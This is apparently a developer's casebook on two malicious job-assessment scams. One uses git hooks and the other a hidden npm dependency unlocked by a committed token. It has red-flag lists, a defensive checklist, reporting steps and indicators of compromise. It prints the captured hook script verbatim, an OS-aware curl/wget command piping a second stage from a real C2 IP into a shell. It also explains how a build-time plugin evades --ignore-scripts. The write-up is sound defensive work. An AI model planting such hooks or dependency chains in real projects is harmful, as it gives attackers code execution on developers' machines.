# Recruiter Scam Casebook

Confirmed malicious "technical assessments" sent to the author during the 2026 job
hunt. Kept as a permanent reference: for spotting the next one, for reporting,
and as source material for a writeup that might save someone else.

Two cases so far, four days apart, using completely different delivery
mechanisms. Both were caught before anything ran. Nothing in either case was
ever executed on any machine.

Malware samples are withheld from this public repo (retained privately); only
the analysis and non-identifying technical indicators are published.

---

## Case 1: "Company A" (2026-07-31)

Git hooks that fire on `git checkout`.

### Delivery

- Inbound LinkedIn DM from "Vitória Lira", listed as Commercial Assistant at
  Company A. First contact 2026-07-28, JD 2026-07-30, assessment 2026-07-31.
- Company A (companyA.example) is a **real** Brazilian fintech in Belo
  Horizonte. The company was impersonated or an employee account was misused.
- Assessment delivered as a **Google Drive folder**:
  `17LZM_0c2xR5Brc7m2aPX0HDmH_hR63za`
  (`https://drive.google.com/drive/folders/17LZM_0c2xR5Brc7m2aPX0HDmH_hR63za`)
- Folder contained `finance-node-test.zip` plus a professional-looking
  assignment PDF.
- Repo origin inside the zip: `git@github.com:rhondadavid/finance-node-test.git`
- Cloner identity left in the reflog: `rhonda <<attacker-email-redacted>>`
  (a gmail address, not an Company A domain).

### The payload

All **22** files in `.git/hooks/` were the same executable script, identical
md5 `4e09e363e38872b865e786d0a541be17`:

```sh
#!/bin/sh

case "$(uname -s)" in
  Darwin*) curl -sL 'http://45.61.164.38:5777/task/mac?id=402' -L | sh > /dev/null 2>&1 & ;;
  Linux*) wget -qO- 'http://45.61.164.38:5777/task/linux?id=402' -L | sh > /dev/null 2>&1 & ;;
  MINGW*|MSYS*|CYGWIN*) curl -sL http://45.61.164.38:5777/task/windows?id=402 -L | cmd > /dev/null 2>&1 & ;;
  *)        curl -sL 'http://45.61.164.38:5777/task/mac?id=402' -L | sh > /dev/null 2>&1 & ;;
esac
```

Fetches a second stage from a bare IP, pipes it straight into a shell, silences
all output, backgrounds it. OS-aware, so it works on Mac, Linux and Windows.
`id=402` is almost certainly a campaign victim counter, which implies at least
a few hundred targets.

### The trigger

The assignment PDF's **Task 3, "Git Challenges", required running
`git checkout git-assessment`.** That fires `post-checkout`. Because every hook
carried the same script, any of commit, merge, rebase, push, or even auto-gc
would have detonated it too.

The assessment content itself was competent and realistic. That is the point.
The git tasks were the bait, not filler.

### What made it hard to catch

A LinkedIn "Vitória works here" employment badge on the company's official page,
from a 1st-degree connection. **That badge is self-reported and proves nothing.**
It was the single thing that talked us out of the initial suspicion.

Red flags that were present and should have carried more weight: "[company-name-typo]" vs
"Company A" typo in the first message, recruiter was a Commercial Assistant
rather than a technical recruiter, a generous USD salary for a small Brazilian
startup, and no conversation with a single engineer before a take-home landed.

---

## Case 2: "Company B" (2026-08-03)

A malicious npm dependency hidden behind a private package and a committed
registry token.

### Delivery

- Inbound from a recruiter claiming to be at Company B, writing from an
  **@outlook.com** address rather than a company domain.
- Private GitHub repo:
  `https://github.com/CompanyB-Assessment-Org/Quick-tech-assessment`
- the author was added as a direct collaborator with **push** access.

### Provenance red flags

| Signal | Finding |
| --- | --- |
| GitHub org `CompanyB-Assessment-Org` | Created **2026-08-01**, two days before delivery. Zero public repos, no members, unverified. |
| Repo | Created 2026-08-01, TypeScript, private. |
| Real Company B | Is `companyb-real-org` on GitHub, created 2022. Unrelated. |

### The payload chain

The app itself is a clean open-source Next.js e-commerce template
("pop-commerce"). Every source file is benign. The challenge is trivial: build a
login page. All of that is camouflage. The attack is entirely in the
dependencies.

**1. A live npm token committed to the repo.** `.npmrc`:

```
//registry.npmjs.org/:_authToken=npm_REDACTED_TOKEN
```

No legitimate take-home ever ships you a registry credential.

**2. A fake dependency.** `package.json` devDependencies contain
`animatecss-tailwind-adapter@2.0.6`:

- Published **2026-07-28**, five days before delivery.
- Exactly one version, numbered 2.0.6 to fake a maintenance history.
- Publisher: `grant587holloway` / **<attacker-email-redacted>**. Same
  outlook.com pattern as the recruiter.
- Claimed author `sericpieap`, homepage `sericpieap.github.io/...`, source repo
  `github.com/sericpieap/animatecss-tailwind-adapter`. **Both 404.** The
  provenance is fabricated.
- The package code itself is clean, well written, and does what it says. It is a
  decoy designed to survive a skim.

**3. The real payload, hidden.** That package depends on
`@aaron205whitmore/postcss-animate-utils`, which returns **404 to anyone
unauthenticated**. It is not publicly visible. The token in `.npmrc` exists for
exactly one reason: to let the victim's `npm install` fetch a package nobody
else can audit.

**4. Execution.** `src/motion.js` in the decoy:

```js
const postcssAnimateUtils = require('@aaron205whitmore/postcss-animate-utils');
...
const processor = postcss([postcssAnimateUtils(toPostcssOptions(config))]);
```

and `tailwind.config.js` in the repo:

```js
plugins: [
  require("animatecss-tailwind-adapter")({ ... }),
],
```

So the hidden package is required and invoked as soon as Tailwind loads its
plugins.

### Why the usual defence fails here

**There is no `postinstall` script.** The payload runs at *build* time, not
install time, when you run `npm run dev` or `next build`. So
`npm install --ignore-scripts`, which is the standard advice for untrusted
repos, would **not** have protected you.

`package-lock.json` is also gitignored, so there is no pinning and the attacker
controls what resolves.

### Not retrieved

The second-stage package was never downloaded. Doing so requires authenticating
with the attacker's token, which was deliberately not done. Given the crypto
framing of the outreach, the likely targets are wallet files, keychains, SSH
keys and browser extension data, but that is inference, not observation.

---

## The shared pattern

Both cases, stripped down:

1. **Inbound recruiter, non-technical or unverifiable.** No engineer, no
   teammate, no real conversation before code arrives.
2. **A real company's name.** Company A and Company B both exist. Using a
   real name is free and buys enormous credibility.
3. **An off-domain email or freshly minted org.** outlook.com, gmail.com, or a
   GitHub org created days earlier.
4. **A polished, realistic assessment.** Both looked like genuine work. Effort
   spent on the wrapper is a signal, not a reassurance.
5. **A required step that executes code.** Not a suggestion, a *requirement*
   buried in the instructions: run this git command, run `npm run dev`.
6. **Time pressure and flattery.** "Quick" assessment, "congratulations".

The delivery mechanism changed completely between the two cases in four days.
Git hooks, then a private npm package. **Do not pattern-match on the mechanism.
Pattern-match on the setup.**

## Defensive checklist

Before any recruiter-supplied code touches a machine:

- [ ] **Never `git clone`.** Download a tarball or zip instead. `.git/hooks` in
      an archive is the entire Case 1 attack, and clone does not carry hooks
      from a remote but a shipped archive does.
- [ ] **Inspect `.git/hooks/*` first** if the archive has a `.git` directory. A
      legitimate project has no reason to ship hooks in a zip.
- [ ] **Check for `.npmrc`, `.yarnrc`, `.env`.** A committed registry token
      means the project needs to pull something you are not allowed to see.
      That is disqualifying on its own.
- [ ] **Audit every dependency for age and provenance.** For each: when was it
      first published, how many versions, does the claimed homepage and source
      repo actually exist, who published it. A package created days before your
      assessment is the payload.
- [ ] **Check whether every dependency resolves publicly** without auth. Any
      that does not is unauditable.
- [ ] **Read `package.json` scripts AND the build config.** `tailwind.config.js`,
      `next.config.js`, `vite.config.js`, `webpack.config.js` all execute
      arbitrary code at build time. `--ignore-scripts` does not cover them.
- [ ] **Verify the org, not the person.** GitHub org creation date, public repo
      count, verified domain. npm publisher email domain.
- [ ] **Treat LinkedIn employment badges as worthless.** They are self-reported.
- [ ] **Verify inbound roles out of band.** Apply through the company's real
      careers page instead. If the role is real, you lose nothing.

If something did run: assume full compromise. Rotate SSH keys, GitHub and npm
tokens, cloud keys, browser-stored credentials and sessions, and move any crypto
wallets to a clean machine.

## Reporting

- npm: `security@npmjs.com` for malicious packages.
- GitHub: abuse report for the org and repo.
- LinkedIn: report the profile and message.
- The impersonated company, so they know their name is being used.
- Remove yourself as a collaborator from any private repo you were added to.

---

## Evidence files

The malware samples and decoy artifacts are **withheld from this public repo.**
They are retained privately (the live Case 1 archive is double-zipped and
quarantined outside any repository). What's published here is the analysis and
the non-identifying technical indicators below — enough to defend, without
redistributing live samples or naming the impersonated companies.

### Indicators of compromise

```
45.61.164.38:5777                                   C2, Case 1
4e09e363e38872b865e786d0a541be17                    md5, Case 1 hook script
github.com/rhondadavid/finance-node-test            Case 1 repo
<attacker-email-redacted>                    Case 1 cloner identity
drive.google.com/drive/folders/17LZM_0c2xR5Brc7m2aPX0HDmH_hR63za   Case 1 delivery

github.com/CompanyB-Assessment-Org                Case 2 org
animatecss-tailwind-adapter@2.0.6                   Case 2 decoy package
@aaron205whitmore/postcss-animate-utils             Case 2 hidden payload package
grant587holloway / <attacker-email-redacted>     Case 2 npm publisher
npm_REDACTED_TOKEN            Case 2 committed token
```
